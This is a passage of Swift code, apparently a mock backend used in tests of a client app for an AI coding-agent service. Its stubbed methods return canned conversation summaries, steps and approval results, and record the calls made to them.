        cloudSucceeded: Bool = true
    ) {
        self.summariesToReturn = summaries
        self.stepsByCascadeId = stepsByCascadeId
        self.succeededInstanceUuidsToReturn = succeededInstanceUuids
        self.cloudSucceededToReturn = cloudSucceeded
    }

    func setOnRefreshLatestSteps(_ hook: (@Sendable () async -> Void)?) {
        self.onRefreshLatestSteps = hook
    }

    func connectDirectLan(
        endpointURLString: String,
        csrfToken: String,
        certSHA256: String?,
        hostName: String,
        isRestoringSavedSession: Bool
    ) async throws -> BackendHandshakeResult {
        throw AntigravityRPCError.httpError(statusCode: 503, body: "Not connected")
    }

    func connectCloudRelay(
        relayURLString: String,
        sessionCookie: String,
        authUser: String?,
        resolvedInstanceUuid: String?,
        relayApiKey: String?,
        hostName: String,
        isRestoringSavedSession: Bool,
        strictTargetMatch: Bool
    ) async throws -> BackendHandshakeResult {
        throw AntigravityRPCError.httpError(statusCode: 503, body: "Not connected")
    }

    func probeHostReachability(allowCrossHostFallback: Bool) async throws -> HostReachabilityProbeResult {
        HostReachabilityProbeResult(latencyMs: 10, isSelectedHostOnline: true)
    }

    func refreshWorkspacesAndSummaries(
        hostScope: AgentsHostFilterScope,
        skipRelayListRefresh: Bool
    ) async throws -> KmpFederatedSyncResult {
        refreshSummariesCount += 1
        return KmpFederatedSyncResult(
            workspaces: [],
            summaries: summariesToReturn,
            succeededInstanceUuids: succeededInstanceUuidsToReturn,
            cloudSucceeded: cloudSucceededToReturn
        )
    }

    func syncSteps(
        cascadeId: String,
        knownStepCount: Int,
        isCloud: Bool,
        instanceUuidOverride: String?
    ) async throws -> [CascadeStep] {
        stepsByCascadeId[cascadeId] ?? []
    }

    func refreshLatestSteps(
        cascadeId: String,
        knownStepCount: Int,
        isCloud: Bool,
        instanceUuidOverride: String?
    ) async throws -> [CascadeStep] {
        refreshLatestStepsCalls.append(cascadeId)
        if let hook = onRefreshLatestSteps {
            await hook()
        }
        return stepsByCascadeId[cascadeId] ?? []
    }

    func forceSyncSteps(
        cascadeId: String,
        knownStepCount: Int,
        isCloud: Bool,
        instanceUuidOverride: String?
    ) async throws -> [CascadeStep] {
        stepsByCascadeId[cascadeId] ?? []
    }

    func startConversation(
        workspaceUri: String,
        initialPrompt: String,
        modelId: String,
        cloudProjectId: String?,
        isCloud: Bool,
        instanceUuidOverride: String?
    ) async throws -> String {
        "cas-created"
    }

    func sendMessage(
        cascadeId: String,
        message: String,
        workspaceUri: String,
        attachments: [ComposerAttachmentChip],
        modelId: String,
        effort: ThinkingEffortLevel,
        mode: CascadeExecutionMode,
        agentPersona: String,
        isCloud: Bool,
        cloudProjectId: String?,
        permissionPreset: AgentPermissionPreset?,
        instanceUuidOverride: String?,
        isOptimisticDraft: Bool
    ) async throws -> KmpSendMessageResult {
        KmpSendMessageResult(resolvedCascadeId: cascadeId, dispatchedLive: true, queuedInOutbox: false)
    }

    func checkApprovalStep(
        cascadeId: String,
        sourceCascadeId: String,
        index: Int,
        origin: String?,
        isCloud: Bool
    ) async throws -> CascadeStep? {
        checkApprovalStepCount += 1
        return (stepsByCascadeId[cascadeId] ?? []).first(where: { $0.stepIndex == index })
    }

    func resolveWaitingInteraction(
        step: CascadeStep,
        decision: InteractionDecision,
        workspaceUri: String?,
        instanceUuidOverride: String?
    ) async throws -> CascadeUserInteractionPayload {
        resolvedInteractions.append((step.stepIndex, decision))
        resolvedTargets.append(step.effectiveApprovalTargetCascadeId)
        if let interactionError { throw interactionError }
        return CascadeUserInteractionPayload(
            cascadeId: step.cascadeId,
            stepIndex: step.stepIndex,
            kind: .runCommand,
            runCommand: .init(
                confirm: decision != .reject,
                proposedCommandLine: step.runCommand?.proposedCommandLine ?? "",
                submittedCommandLine: step.runCommand?.commandLine ?? "",
                faceIdVerified: true
            )
        )
    }

    func cancelActiveTurn(cascadeId: String, instanceUuidOverride: String?) async throws {}

    func resetTransportConnectionPool(reason: String, force: Bool) async {
        resetPoolReasons.append(reason)
    }

    func replayPendingOutbox(modelId: String, effort: ThinkingEffortLevel, mode: CascadeExecutionMode) async -> Int { 0 }
    func switchToRelayInstance(_ instance: RelayInstanceInfo) async {}
    nonisolated func summaryUpdatesStream() -> AsyncStream<[CascadeSummary]> { AsyncStream { $0.finish() } }
    nonisolated func onBackground() {}
    func onForeground() async {}
    func disconnectAndClearCredentials() async {}
}
